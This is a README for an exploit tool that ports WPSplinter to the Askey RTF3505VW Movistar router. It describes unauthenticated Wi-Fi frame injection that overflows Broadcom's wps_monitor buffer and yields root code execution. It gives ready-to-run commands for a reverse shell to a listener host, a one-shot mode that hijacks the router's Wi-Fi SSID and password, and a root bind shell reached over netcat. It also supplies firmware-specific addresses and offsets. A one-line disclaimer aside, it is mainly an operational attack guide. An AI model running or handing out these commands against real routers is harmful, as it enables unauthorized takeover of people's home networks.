# WPSplinter — Askey RTF3505VW Port

Port of [WPSplinter](https://github.com/ricardojoserf/WPSplinter) (Broadcom `wps_monitor` RCE) to the **Askey RTF3505VW** (Movistar GPON HGU).

**Unauthenticated** WPS frame injection over Wi-Fi → root code execution → Wi-Fi takeover + bind shell. One shot, no prior network access needed.

> **Full write-up (with screenshots):** https://ionavel.github.io/posts/wps-rce-on-movistar-router/

## What This Does

From a monitor-mode Wi-Fi adapter, with no connection to the target network:

1. Injects a fake WPS handshake (raw 802.11 frame injection)
2. Exploits a fragment-reassembly buffer overflow in `wps_monitor` (EAP-WSC, `declared_len=0xFFFF`)
3. Executes MIPS32 big-endian shellcode as root on the router
4. Changes the Wi-Fi SSID and password (`--pwn` mode)
5. Opens a bind shell on a specified port (`--bindport`)

## Target

| Property | Value |
|---|---|
| Router | Askey RTF3505VW (Movistar GPON HGU) |
| Firmware | `ES_s00.00_g003_R3505VWSTD203_n43` |
| Architecture | MIPS32 big-endian, non-PIE EXEC |
| Protections | None — `.bss` is RWX, no ASLR, no NX |
| STA base | `0x004378B0` (from `ap_eap_sm_init`) |

## Requirements

- Linux with a **monitor-mode capable** Wi-Fi adapter (e.g., Alfa AWUS036ACH)
- Python 3 with [scapy](https://scapy.net/) installed
- Root privileges (raw socket injection)

```bash
pip install --user scapy
```

## Usage

### Check mode (safe, confirms vulnerability without code execution)

```bash
sudo ~/venvs/scapy/bin/python3 \
  WPSplinter.py -i <interface> -b <router-bssid> \
  -t askey_rtf3505vw --mode check
```

### Reverse shell

```bash
# Terminal 1: start listener
nc -lvnp 4444

# Terminal 2: fire exploit
sudo ~/venvs/scapy/bin/python3 \
  WPSplinter.py -i <interface> -b <router-bssid> \
  -t askey_rtf3505vw --mode rce --lhost <your-ip> --lport 4444
```

### One-shot pwn + bind shell

Changes the router's Wi-Fi SSID/password and opens a root bind shell in a single shot:

```bash
sudo ~/venvs/scapy/bin/python3 \
  WPSplinter.py -i <interface> -b <router-bssid> \
  -t askey_rtf3505vw --mode rce --pwn --bindport 31337
```

Then join the `pwned` Wi-Fi network (password `12345678`) and connect:

```bash
nc 192.168.1.1 31337
```

### Undo Wi-Fi changes

From the shell, or simply reboot the router:

```bash
export LD_LIBRARY_PATH=/lib:/lib/private:/usr/lib
nvram set wl0_ssid=<original-ssid>
nvram set wl0_wpa_psk=<original-psk>
nvram commit
```

## Operational Notes

- **One shot per boot**: the exploit kills `wps_monitor`. Reboot the router before retrying.
- **RF-kill**: `rfkill unblock <phy>` if the adapter is soft-blocked after boot.
- **WPS lockdown**: reboot the router if you see "WPS session locked".
- **No prompt**: the shell has no prompt (raw `dup2` socket, no controlling TTY). Commands execute blind — type `id`, press Enter, see the output.
- **scapy path**: `sudo` doesn't see `--user` pip installs. Use a dedicated venv: `python3 -m venv ~/venvs/scapy && ~/venvs/scapy/bin/pip install scapy`, then run with `sudo ~/venvs/scapy/bin/python3`.

## The Vulnerability

Broadcom's `wps_monitor` daemon reassembles fragmented EAP-WSC messages into a fixed `.bss` buffer. The declared-length field (`declared_len`) is checked with a `sltu` comparison against the buffer size, but a value of `0xFFFF` bypasses this guard entirely. A multi-fragment WSC message then overflows the reassembly buffer and overwrites function pointers (`STA+0x1048`, `STA+0x104c`) with the shellcode address. Because `.bss` is mapped RWX (no NX), the shellcode executes in place.

Vulnerability discovered and reported by [Quentin Kaiser](https://github.com/qkaiser). PoC exploit by [Ricardo José RF](https://github.com/ricardojoserf/WPSplinter).

## What Changed From the Original

The port required changing **one value**: the STA struct base address (`sta_addr`), from `0x438C60` (MitraStar) to `0x4378B0` (Askey RTF3505VW). Every struct-relative offset is identical between the two firmware builds.

New functionality added in this port:

- **`--pwn` mode**: fire-and-forget Wi-Fi SSID/PSK change via `nvram set` + `nvram commit`
- **`--pwn --bindport` combined mode**: `fork()` shellcode — child changes Wi-Fi config and exits, parent opens a bind shell
- **`--mode check`**: safe vulnerability confirmation (no code execution)
- **`ASKEY_RTF3505VW` target profile**: ready-to-use profile with all derived addresses

## Credits

- [Ricardo José RF](https://github.com/ricardojoserf/WPSplinter) — original WPSplinter PoC exploit and the base codebase this port builds on
- [Quentin Kaiser](https://github.com/qkaiser) — vulnerability discovery and research on Broadcom `wps_monitor` internals

## Disclaimer

This tool is provided for **educational and authorized security testing purposes only**.

## License

[MIT](LICENSE) — see file for details.
